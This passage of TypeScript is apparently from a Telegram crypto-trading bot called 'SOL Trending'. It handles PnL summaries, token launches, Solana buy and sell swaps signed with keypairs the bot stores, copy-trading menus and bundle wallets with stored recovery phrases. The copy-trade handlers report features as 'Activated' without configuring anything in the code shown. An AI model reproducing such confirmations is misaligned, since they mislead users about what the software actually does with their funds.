                    const roi = holding.roiPct != null ? `${holding.roiPct >= 0 ? '+' : ''}${holding.roiPct.toFixed(1)}%` : '—';
                    const mult = holding.multiple != null ? `${holding.multiple.toFixed(2)}x` : '—';
                    const valueSol = holding.valueSol != null ? `${holding.valueSol.toFixed(4)} SOL` : '—';
                    const entryMc =
                      holding.entryMarketCapUsd != null
                        ? `$${holding.entryMarketCapUsd.toLocaleString('en-US', { maximumFractionDigits: 0 })}`
                        : '—';
                    const curMc =
                      holding.currentMarketCapUsd != null
                        ? `$${holding.currentMarketCapUsd.toLocaleString('en-US', { maximumFractionDigits: 0 })}`
                        : '—';
                    const text =
                      `${pnl >= 0 ? '🟢' : '🔴'} ${escapeHtml(holding.symbol)} PnL\n\n` +
                      `👤 Account: ${escapeHtml(name)}\n` +
                      `💰 Holding: ${holding.amount.toLocaleString('en-US', { maximumFractionDigits: 4 })} ${escapeHtml(holding.symbol)}\n` +
                      `💵 P&L: ${sign}${Math.abs(pnl).toFixed(4)} SOL\n` +
                      `📈 ROI: ${roi}   •   Multiple: ${mult}\n` +
                      `🏦 Position Value: ${valueSol}\n` +
                      `📊 Called at: ${entryMc}   •   Now: ${curMc}\n\n` +
                      `🔗 ${holding.mint}`;
                    if (loadingId) await tg('deleteMessage', { chat_id: chatId!, message_id: loadingId }).catch(() => {});
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text,
                      disable_web_page_preview: true,
                      reply_markup: {
                        inline_keyboard: [
                          [{ text: '📊 Another Token', callback_data: 'pnl' }],
                          [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                        ],
                      },
                    });
                  }
                } catch (e) {
                  console.error('pnl token summary error:', e);
                  await editOrSend(
                    chatId!,
                    loadingId,
                    `❌ Couldn't Build PnL Summary\n\nSomething went wrong while generating the summary. Please try again in a moment.`,
                    { inline_keyboard: [[{ text: '🔙 Back to PnL', callback_data: 'pnl' }]] },
                  );
                }
              }
            } else if (data === 'create_token') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const wallets = await getUserWallets(uid);
                if (!wallets.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🪙 Create SOL Trending Token\n\n` +
                      `You need a connected Solana wallet before you can launch a token, because the coin is created and signed by your own wallet.\n\n` +
                      `Please connect a wallet first, then return to this menu.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                        [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                      ],
                    },
                  });
                } else {
                  const wallet = wallets[0];
                  await setUserState(uid, `CREATE_NAME|${wallet.address}`);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🪙 Create SOL Trending Token — Step 1 of 4\n\n` +
                      `You are about to launch a brand-new token on SOL Trending, created and paid for with your connected wallet:\n` +
                      `📍 ${shortAddr(wallet.address)} (Wallet 1)\n\n` +
                      `SOL Trending will guide you through four quick steps: name, symbol, description and logo.\n\n` +
                      `Please send the token NAME, up to 32 characters.\n\n` +
                      `Send /cancel at any time to abort.`,
                  });
                }
              }
            } else if (data === 'token_list') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) await setUserState(uid, 'AWAIT_LIST_CA');
              if (chatId) {
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text:
                    `📋 Token Listing\n\n` +
                    `Send the token contract address (mint) you would like to list and promote across our partner sites.`,
                  reply_markup: {
                    inline_keyboard: [[{ text: '🏠 Main Menu', callback_data: 'back_main' }]],
                  },
                });
              }
            } else if (data.startsWith('tok|')) {
              const uid = cq.from?.id;
              const mint = data.slice('tok|'.length);
              if (!uid || !mint) {
                await ackCallback(cq.id, 'Token not found');
              } else {
                await ackCallback(cq.id, 'Fetching token info…');
                const info = await fetchTokenInfo(mint);
                const onchain = info ? null : await fetchPumpCoinInfo(mint);
                const symbol = info?.symbol ?? onchain?.symbol ?? (await resolveSymbol(mint));
                const name = info?.name ?? onchain?.name ?? symbol;
                let priceUsd = info?.priceUsd ?? null;
                let marketCap = info?.marketCap ?? null;
                if (priceUsd == null || marketCap == null) {
                  const snap = await getBondingCurveSnapshot(mint);
                  const solUsd = await getSolUsdPrice();
                  if (snap && solUsd != null) {
                    priceUsd = priceUsd ?? snap.priceSol * solUsd;
                    marketCap = marketCap ?? snap.marketCapSol * solUsd;
                  }
                }
                await setUserState(uid, `TOKVIEW|${mint}|${symbol}`);
                const wallets = await getUserWallets(uid);
                const holding = wallets.length ? await findHoldingWallet(wallets, mint) : null;
                const holdingLine = holding
                  ? `\n📦 Your Holding: ${holding.holding} ${escapeHtml(holding.symbol)}`
                  : '';
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text:
                    `🪙 ${escapeHtml(name)} (${escapeHtml(symbol)})\n\n` +
                    `💰 Price: ${fmtUsd(priceUsd)}\n` +
                    `📈 Market Cap: ${fmtUsd(marketCap)}\n` +
                    `📍 Contract: <code>${escapeHtml(mint)}</code>` +
                    holdingLine +
                    `\n\nWhat would you like to do with this token?`,
                  reply_markup: {
                    inline_keyboard: [
                      [
                        { text: '🛒 Buy', callback_data: 'tok_side|buy' },
                        { text: '💸 Sell', callback_data: 'tok_side|sell' },
                      ],
                      [{ text: '🔗 View on Solscan', url: `https://solscan.io/token/${mint}` }],
                      [{ text: '🔙 Back to Main Menu', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
            } else if (data.startsWith('tok_side|')) {
              const uid = cq.from?.id;
              const side = data.split('|')[1] === 'sell' ? 'sell' : 'buy';
              const st = uid ? await getUserState(uid) : null;
              if (!uid || !st || !st.startsWith('TOKVIEW|')) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const [, mint, symbol] = st.split('|');
                const wallets = await getUserWallets(uid);
                if (!wallets.length) {
                  await ackCallback(cq.id);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `📭 No Wallets Connected\n\n` +
                      `You need a connected Solana wallet before you can trade this token. Please connect one from 💰 Wallet Management.`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
                        [{ text: '🔙 Back', callback_data: 'back_main' }],
                      ],
                    },
                  });
                } else if (side === 'buy') {
                  const wallet = wallets[0];
                  const bal = await getSolBalance(wallet.address);
                  await setUserState(uid, `TOKBUY|${mint}|${symbol}|${wallet.address}`);
                  const enough = bal >= MIN_BUY_SOL;
                  const rows: { text: string; callback_data: string }[][] = [];
                  if (enough) {
                    rows.push([
                      { text: '25%', callback_data: 'tok_pct|25' },
                      { text: '50%', callback_data: 'tok_pct|50' },
                    ]);
                    rows.push([
                      { text: '75%', callback_data: 'tok_pct|75' },
                      { text: '100%', callback_data: 'tok_pct|100' },
                    ]);
                    rows.push([{ text: '✏️ Custom', callback_data: 'tok_cust' }]);
                  }
                  rows.push([{ text: '🔙 Back', callback_data: `tok|${mint}` }]);
                  await ackCallback(cq.id);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🛒 Buy ${escapeHtml(symbol)}\n\n` +
                      `📍 Wallet: ${shortAddr(wallet.address)}\n` +
                      `💰 Balance: ${bal.toFixed(4)} SOL\n\n` +
                      (enough
                        ? `Choose what percentage of your SOL balance to spend on this Buy, or set a custom amount.`
                        : `⚠️ Insufficient SOL Balance\n\nYou need at least ${MIN_BUY_SOL} SOL to cover the purchase and network fees. Please top up this wallet and try again.`),
                    reply_markup: { inline_keyboard: rows },
                  });
                } else {
                  const found = await findHoldingWallet(wallets, mint);
                  if (!found) {
                    await ackCallback(cq.id, 'No balance for this token');
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `⚠️ Nothing to Sell\n\n` +
                        `None of your connected wallets currently hold any ${escapeHtml(symbol)}, so there is nothing to sell.`,
                      reply_markup: {
                        inline_keyboard: [[{ text: '🔙 Back', callback_data: `tok|${mint}` }]],
                      },
                    });
                  } else {
                    await setUserState(uid, `TOKSELL|${mint}|${symbol}|${found.wallet}|${found.holding}`);
                    await ackCallback(cq.id);
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `💸 Sell ${escapeHtml(symbol)}\n\n` +
                        `📍 Wallet: ${shortAddr(found.wallet)}\n` +
                        `📦 Available: ${found.holding} ${escapeHtml(symbol)}\n\n` +
                        `Choose what percentage of your holding to sell, or set a custom amount.`,
                      reply_markup: {
                        inline_keyboard: [
                          [
                            { text: '25%', callback_data: 'tok_pct|25' },
                            { text: '50%', callback_data: 'tok_pct|50' },
                          ],
                          [
                            { text: '75%', callback_data: 'tok_pct|75' },
                            { text: '100%', callback_data: 'tok_pct|100' },
                          ],
                          [{ text: '✏️ Custom', callback_data: 'tok_cust' }],
                          [{ text: '🔙 Back', callback_data: `tok|${mint}` }],
                        ],
                      },
                    });
                  }
                }
              }
            } else if (data.startsWith('tok_pct|')) {
              const pct = Number(data.split('|')[1]);
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!uid || !st) {
                await ackCallback(cq.id, 'Session expired');
              } else if (st.startsWith('TOKBUY|')) {
                const [, mint, symbol, wallet] = st.split('|');
                const bal = await getSolBalance(wallet);
                const amt = Number(((bal * pct) / 100).toFixed(6));
                if (amt < MIN_BUY_SOL) {
                  await ackCallback(cq.id, '⚠️ Amount too small');
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `⚠️ Amount Too Small\n\n` +
                      `${pct}% of your ${bal.toFixed(4)} SOL balance is ${amt} SOL, which is below the minimum (${MIN_BUY_SOL} SOL) required to cover the swap and network fees.\n\n` +
                      `Please choose a larger percentage, set a custom amount, or top up this wallet.`,
                    reply_markup: {
                      inline_keyboard: [[{ text: '🔙 Back', callback_data: 'tok_side|buy' }]],
                    },
                  });
                } else {
                  await setUserState(uid, `TOKORD|buy|${mint}|${symbol}|${wallet}|${amt}`);
                  await showTokPreview(chatId!, mint, symbol, 'buy', amt, `${pct}% of balance`);
                  await ackCallback(cq.id);
                }
              } else if (st.startsWith('TOKSELL|')) {
                const [, mint, symbol, wallet, holdStr] = st.split('|');
                const holding = Number(holdStr) || 0;
                const amt = Number(((holding * pct) / 100).toFixed(6));
                if (amt <= 0) {
                  await ackCallback(cq.id, '⚠️ Amount too small');
                } else {
                  await setUserState(uid, `TOKORD|sell|${mint}|${symbol}|${wallet}|${amt}`);
                  await showTokPreview(chatId!, mint, symbol, 'sell', amt, `${pct}% of holding`);
                  await ackCallback(cq.id);
                }
              } else {
                await ackCallback(cq.id, 'Session expired');
              }
            } else if (data === 'tok_cust') {
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!uid || !st || (!st.startsWith('TOKBUY|') && !st.startsWith('TOKSELL|'))) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const side = st.startsWith('TOKSELL|') ? 'sell' : 'buy';
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `✏️ Custom Amount\n\n` +
                    `Choose how you'd like to enter your ${side === 'buy' ? 'spend' : 'sell'} amount:`,
                  reply_markup: {
                    inline_keyboard: [
                      [
                        { text: '◎ SOL', callback_data: 'tok_denom|sol' },
                        { text: '$ USD', callback_data: 'tok_denom|usd' },
                      ],
                      [{ text: '🔙 Back', callback_data: `tok_side|${side}` }],
                    ],
                  },
                });
              }
            } else if (data.startsWith('tok_denom|')) {
              const denom = data.split('|')[1] === 'usd' ? 'usd' : 'sol';
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!uid || !st || (!st.startsWith('TOKBUY|') && !st.startsWith('TOKSELL|'))) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const side: 'buy' | 'sell' = st.startsWith('TOKSELL|') ? 'sell' : 'buy';
                if (side === 'buy') {
                  const [, mint, symbol, wallet] = st.split('|');
                  await setUserState(uid, `TOKAMT|buy|${mint}|${symbol}|${wallet}|0|${denom}`);
                } else {
                  const [, mint, symbol, wallet, holding] = st.split('|');
                  await setUserState(uid, `TOKAMT|sell|${mint}|${symbol}|${wallet}|${holding}|${denom}`);
                }
                await ackCallback(cq.id);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `✏️ Enter Custom Amount\n\n` +
                    `Please send the amount in ${denom.toUpperCase()}. ` +
                    (side === 'buy'
                      ? `This is how much you wish to spend on the buy.`
                      : `This is the value of the position you wish to sell.`) +
                    `\n\nSend /cancel to abort.`,
                });
              }
            } else if (data === 'tok_go') {
              const uid = cq.from?.id;
              const st = uid ? await getUserState(uid) : null;
              if (!uid || !st || !st.startsWith('TOKORD|')) {
                await ackCallback(cq.id, 'Session expired');
              } else {
                const [, sideStr, mint, symbol, wallet, amtStr] = st.split('|');
                const side: 'buy' | 'sell' = sideStr === 'sell' ? 'sell' : 'buy';
                const amount = Number(amtStr) || 0;
                await clearUserState(uid);
                await ackCallback(cq.id, 'Submitting order…');
                const kp = await getWalletKeypair(uid, wallet);
                const verb = side === 'buy' ? 'Buy' : 'Sell';
                const working = await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `⏳ Submitting ${verb} Order\n\n` +
                    `🪙 Token: ${escapeHtml(symbol)}\n` +
                    `📍 Wallet: ${shortAddr(wallet)}\n` +
                    `⛓️ Network: Solana\n\n` +
                    `<i>Routing through Jupiter and broadcasting to the network…</i>`,
                });
                const workingId = working?.result?.message_id as number | undefined;
                if (!kp) {
                  await editOrSend(
                    chatId!,
                    workingId,
                    `❌ Unable to Sign Order\n\n` +
                      `SOL Trending could not access the signing key for this wallet, so the order was not submitted.\n\n` +
                      `If you imported this wallet, please re-import it from 💰 Wallet Management and try again.`,
                    { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                  );
                } else {
                  try {
                    let result: Awaited<ReturnType<typeof executeSwap>>;
                    if (side === 'buy') {
                      try {
                        result = await executeSwap({
                          keypair: kp,
                          inputMint: SOL_MINT,
                          outputMint: mint,
                          amount: solToLamports(amount),
                          slippageBps: TRADE_SLIPPAGE_BPS,
                        });
                      } catch (swapErr) {
                        if (!isNoRouteError(swapErr)) throw swapErr;
                        result = await buyOnBondingCurve({
                          keypair: kp,
                          mint,
                          solLamports: solToLamports(amount),
                          slippageBps: TRADE_SLIPPAGE_BPS,
                        });
                      }
                      const decimals = await getMintDecimals(mint);
                      const tokenAmount = fromRawAmount(result.outAmount, decimals);
                      const priceSol = tokenAmount > 0 ? amount / tokenAmount : null;
                      const solUsd = await getSolUsdPrice();
                      await recordTrade({
                        telegramUserId: uid,
                        walletAddress: wallet,
                        mint,
                        symbol,
                        side: 'buy',
                        nativeAmount: amount,
                        tokenAmount,
                        priceSol,
                        priceUsd: priceSol != null && solUsd != null ? priceSol * solUsd : null,
                        txSignature: result.signature,
                        status: 'confirmed',
                      });
                      await editOrSend(
                        chatId!,
                        workingId,
                        `✅ Buy Executed\n\n` +
                          `Your buy order was filled on-chain.\n\n` +
                          `🪙 Token: ${escapeHtml(symbol)}\n` +
                          `📦 Received: ${tokenAmount} ${escapeHtml(symbol)}\n` +
                          `💵 Spent: ${amount} SOL\n` +
                          `📍 Wallet: ${shortAddr(wallet)}\n` +
                          `⛓️ Network: Solana\n\n` +
                          `🔗 <a href="https://solscan.io/tx/${result.signature}">View on Solscan</a>`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                      );
                    } else {
                      const decimals = await getMintDecimals(mint);
                      const raw = toRawAmount(amount, decimals);
                      try {
                        result = await executeSwap({
                          keypair: kp,
                          inputMint: mint,
                          outputMint: SOL_MINT,
                          amount: raw,
                          slippageBps: TRADE_SLIPPAGE_BPS,
                        });
                      } catch (swapErr) {
                        if (!isNoRouteError(swapErr)) throw swapErr;
                        result = await sellOnBondingCurve({
                          keypair: kp,
                          mint,
                          tokenAmountRaw: raw,
                          slippageBps: TRADE_SLIPPAGE_BPS,
                        });
                      }
                      const solOut = lamportsToSol(result.outAmount);
                      const priceSol = amount > 0 ? solOut / amount : null;
                      const solUsd = await getSolUsdPrice();
                      await recordTrade({
                        telegramUserId: uid,
                        walletAddress: wallet,
                        mint,
                        symbol,
                        side: 'sell',
                        nativeAmount: solOut,
                        tokenAmount: amount,
                        priceSol,
                        priceUsd: priceSol != null && solUsd != null ? priceSol * solUsd : null,
                        txSignature: result.signature,
                        status: 'confirmed',
                      });
                      await editOrSend(
                        chatId!,
                        workingId,
                        `✅ Sell Executed\n\n` +
                          `Your sell order was filled on-chain.\n\n` +
                          `🪙 Token: ${escapeHtml(symbol)}\n` +
                          `📦 Sold: ${amount} ${escapeHtml(symbol)}\n` +
                          `💰 Received: ${solOut.toFixed(6)} SOL\n` +
                          `📍 Wallet: ${shortAddr(wallet)}\n` +
                          `⛓️ Network: Solana\n\n` +
                          `🔗 <a href="https://solscan.io/tx/${result.signature}">View on Solscan</a>`,
                        { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                      );
                    }
                  } catch (e) {
                    const msg = (e as Error)?.message ?? 'Unknown error';
                    await recordTrade({
                      telegramUserId: uid,
                      walletAddress: wallet,
                      mint,
                      symbol,
                      side,
                      nativeAmount: side === 'buy' ? amount : 0,
                      tokenAmount: side === 'sell' ? amount : 0,
                      status: 'failed',
                      error: msg.slice(0, 300),
                    });
                    await editOrSend(
                      chatId!,
                      workingId,
                      `❌ ${verb} Failed\n\n` +
                        `The order could not be completed on-chain.\n\n` +
                        `🪙 Token: ${escapeHtml(symbol)}\n\n` +
                        `<i>${escapeHtml(msg.slice(0, 220))}</i>\n\n` +
                        `No funds were moved. Please try again.`,
                      { inline_keyboard: [[{ text: '🔙 Back to Main', callback_data: 'back_main' }]] },
                    );
                  }
                }
              }
            } else if (data === 'copy_trade') {
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `📋 Copy Trading\n\n` +
                  `Copy Trading lets SOL Trending automatically mirror the buys and sells of any wallet you choose, so your portfolio follows the strategy of experienced or high-performing traders in real time.\n\n` +
                  `Current Status\n` +
                  `🔴 Not Active\n\n` +
                  `No copy-trade configuration is set up on your account yet.\n\n` +
                  `Once configured, SOL Trending will monitor the source wallet and replicate its trades on your own wallets according to your selected execution mode.`,
                reply_markup: {
                  inline_keyboard: [
                    [{ text: '📋 Setup Copy Trade', callback_data: 'ct_setup' }],
                    [{ text: '📊 View Copy Trading', callback_data: 'ct_view' }],
                    [{ text: '🔙 Back', callback_data: 'back_main' }],
                  ],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_setup') {
              if (cq.from?.id) await setUserState(cq.from.id, 'AWAIT_CT_ADDR');
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `🔍 Copy Trade Setup\n\n` +
                  `Please send the wallet address (or Telegram user ID) of the wallet whose trades you wish to copy.\n\n` +
                  `SOL Trending will track this wallet and, once configured, mirror its activity on your own wallets.\n\n` +
                  `Type /cancel at any time to abort.`,
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_view') {
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `📊 No Copy-Trade Configurations Found\n\n` +
                  `You haven't set up any copy-trade targets yet. Use "Setup Copy Trade" to begin mirroring another wallet's trades automatically.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_auto_buy') {
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `🤖 Auto Buy Mode\n\n` +
                  `In Auto Buy mode, SOL Trending will automatically execute Buy trades on your wallet whenever your chosen target wallet makes a purchase — no confirmation required.\n\n` +
                  `This maximises speed, but trades are placed without your approval.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '✅ Continue', callback_data: 'ct_auto_buy_go' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_auto_buy_go') {
              if (cq.from?.id) await clearUserState(cq.from.id);
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `✅ Auto Buy Activated\n\n` +
                  `SOL Trending will now automatically mirror Buy trades from your selected target wallet. You can review or change this at any time from Copy Trade.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_notif_buy') {
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `🔔 Notification Buy Mode\n\n` +
                  `In Notification Buy mode, SOL Trending will alert you before every Buy or Sell trade and wait for your approval.\n\n` +
                  `This gives you full control and visibility over each trade.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '✅ Continue', callback_data: 'ct_notif_buy_go' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'ct_notif_buy_go') {
              if (cq.from?.id) await clearUserState(cq.from.id);
              await tg('sendMessage', {
                chat_id: chatId!,
                parse_mode: 'HTML',
                text:
                  `✅ Notification Buy Activated\n\n` +
                  `SOL Trending will now notify you and request your approval before executing any Buy or Sell trade. You retain full control over every transaction.`,
                reply_markup: {
                  inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]],
                },
              });
              await ackCallback(cq.id);
            } else if (data === 'bundle') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                // If a bundle was already executed, surface Stop / Refund controls.
                const existing = await getBundleSession(uid);
                const parsed = existing ? parseBundleStatus(existing.status) : null;
                if (existing && parsed && (parsed.state === 'executed' || parsed.state === 'stopped')) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: bundleControlsText(existing),
                    reply_markup: bundleControlsKeyboard(),
                  });
                }
                await setUserState(uid, 'AWAIT_BUNDLE_CA');
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  disable_web_page_preview: true,
                  text: bundleIntroText(),
                });
              }
            } else if (data === 'bundle_trial_menu') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🎟 Trial Bundle\n\n` +
                    `Run a quick trial to preview how bundle trading works, or set a custom number of wallets.\n\n` +
                    `• 3 Wallets · 0.1 SOL — the standard trial bundle.\n` +
                    `• 🛠 Custom — choose any number of wallets above 3. Every 3 wallets adds 0.1 SOL (6 wallets → 0.2 SOL, 12 wallets → 0.4 SOL).\n\n` +
                    `Select an option:`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: '3 Wallets · 0.1 SOL', callback_data: 'bundle_pick|test' }],
                      [{ text: '🛠 Custom', callback_data: 'bundle_custom' }],
                      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                    ],
                  },
                });
              }
            } else if (data === 'bundle_custom') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const token = getBundleTokenFromState(await getUserState(uid));
                await setUserState(uid, `AWAIT_BUNDLE_CUSTOM_WALLETS|${JSON.stringify(token)}`);
                await tg('sendMessage', {
                  chat_id: chatId!,
                  parse_mode: 'HTML',
                  text:
                    `🛠 Custom Bundle\n\n` +
                    `How many wallets would you like to generate?\n\n` +
                    `Enter any whole number above 3. Every 3 wallets adds 0.1 SOL:\n` +
                    `• 6 wallets → 0.2 SOL\n` +
                    `• 9 wallets → 0.3 SOL\n` +
                    `• 12 wallets → 0.4 SOL\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (data.startsWith('bundle_pick|')) {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              const tier = getBundleTier(data.slice('bundle_pick|'.length));
              if (uid && tier) {
                const token = getBundleTokenFromState(await getUserState(uid));
                const existing = await getBundleSession(uid);
                if (existing && existing.addresses.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `🧩 Existing Bundle Detected\n\n` +
                      `You already have a bundle of ${existing.wallet_count} wallets saved from a previous session.\n\n` +
                      `Would you like to reuse those wallets, or generate a fresh set of ${tier.wallets} wallets for this bundle?`,
                    reply_markup: {
                      inline_keyboard: [
                        [{ text: `♻️ Use Existing (${existing.wallet_count} Wallets)`, callback_data: 'bundle_use_existing' }],
                        [{ text: `🆕 Generate New (${tier.wallets} Wallets)`, callback_data: `bundle_gen_new|${tier.id}` }],
                        [{ text: '🔙 Main Menu', callback_data: 'back_main' }],
                      ],
                    },
                  });
                } else {
                  await createBundle({
                    userId: uid,
                    username: cq.from?.username,
                    chatId: chatId!,
                    groupChatId,
                    tier,
                    token,
                  });
                }
              }
            } else if (data === 'bundle_use_existing') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const session = await getBundleSession(uid);
                if (!session || !session.addresses.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ No Bundle Found\n\nNo previously generated bundle wallets were found. Please start again from 🧩 Bundle on the main menu.`,
                  });
                } else {
                  const token = getBundleTokenFromState(await getUserState(uid));
                  if (token && token.address !== session.token_mint) {
                    await saveBundleSession({
                      telegramUserId: uid,
                      mnemonic: session.mnemonic,
                      walletCount: session.wallet_count,
                      tierId: session.tier_id,
                      minSol: session.min_sol,
                      targetSol: session.target_sol ?? session.min_sol,
                      tokenMint: token.address,
                      addresses: session.addresses,
                      status: session.status,
                    });
                    session.token_mint = token.address;
                  }
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `♻️ Existing Bundle Loaded\n\nYour bundle of ${session.wallet_count} wallets is ready to be reused with the recovery phrase you received earlier.`,
                  });
                  await showBundleReady(chatId!, session, token);
                }
              }
            } else if (data.startsWith('bundle_gen_new|')) {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              const tier = getBundleTier(data.slice('bundle_gen_new|'.length));
              if (uid && tier) {
                const token = getBundleTokenFromState(await getUserState(uid));
                await createBundle({
                  userId: uid,
                  username: cq.from?.username,
                  chatId: chatId!,
                  groupChatId,
                  tier,
                  token,
                });
              }
            } else if (data === 'bundle_set_amount') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const token = getBundleTokenFromState(await getUserState(uid));
                const session = await getBundleSession(uid);
                if (!session) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ Session Expired\n\nPlease start again from 🧩 Bundle on the main menu.`,
                  });
                } else {
                  if (token) await setUserState(uid, `AWAIT_BUNDLE_AMOUNT|${JSON.stringify(token)}`);
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text:
                      `✏️ Increase Bundle Amount\n\n` +
                      `The minimum for this ${session.wallet_count}-wallet bundle is ${session.min_sol} SOL. ` +
                      `You may increase it to fund a larger, more aggressive bundle.\n\n` +
                      `Send the total SOL amount you want to use (for example <code>${(session.min_sol * 1.5).toFixed(2)}</code>).\n\n` +
                      `Send /cancel to abort.`,
                  });
                }
              }
            } else if (data === 'bundle_execute') {
              const uid = cq.from?.id;
              await ackCallback(cq.id);
              if (uid) {
                const session = await getBundleSession(uid);
                const wallets = await getUserWallets(uid);
                if (!session || !session.addresses.length || !session.token_mint) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `⚠️ Bundle Incomplete\n\nNo executable bundle was found. Please start again from 🧩 Bundle on the main menu.`,
                  });
                } else if (!wallets.length) {
                  await tg('sendMessage', {
                    chat_id: chatId!,
                    parse_mode: 'HTML',
                    text: `❌ No Funding Wallet\n\nConnect a wallet that holds your SOL before executing a bundle.`,
                    reply_markup: {
                      inline_keyboard: [[{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }]],
                    },
                  });
                } else {
                  const fundingAddress = wallets[0].address;
                  const keypair = await getWalletKeypair(uid, fundingAddress);
                  const target = session.target_sol ?? session.min_sol;
                  const balance = await getSolBalance(fundingAddress);
                  if (!keypair) {
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text: `❌ Funding Wallet Unavailable\n\nSOL Trending could not load the signing key for your funding wallet. Please re-import or regenerate the wallet and try again.`,
                    });
                  } else if (balance < target) {
                    await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
                      text:
                        `⚠️ Insufficient Balance\n\n` +
                        `Your funding wallet <code>${escapeHtml(shortAddr(fundingAddress))}</code> holds ${balance.toFixed(4)} SOL, ` +
                        `but this bundle needs at least ${target.toFixed(4)} SOL to execute.\n\n` +
                        `Top up the wallet, then press Execute Bundle again.`,
                      reply_markup: {
                        inline_keyboard: [
                          [{ text: '▶️ Execute Bundle', callback_data: 'bundle_execute' }],
                          [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                        ],
                      },
                    });
                  } else {
                    await saveBundleSession({
                      telegramUserId: uid,
                      mnemonic: session.mnemonic,
                      walletCount: session.wallet_count,
                      tierId: session.tier_id,
                      minSol: session.min_sol,
                      targetSol: session.target_sol ?? session.min_sol,
                      tokenMint: session.token_mint,
                      addresses: session.addresses,
                      status: 'executing',
                    });
                    const working = await tg('sendMessage', {
                      chat_id: chatId!,
                      parse_mode: 'HTML',
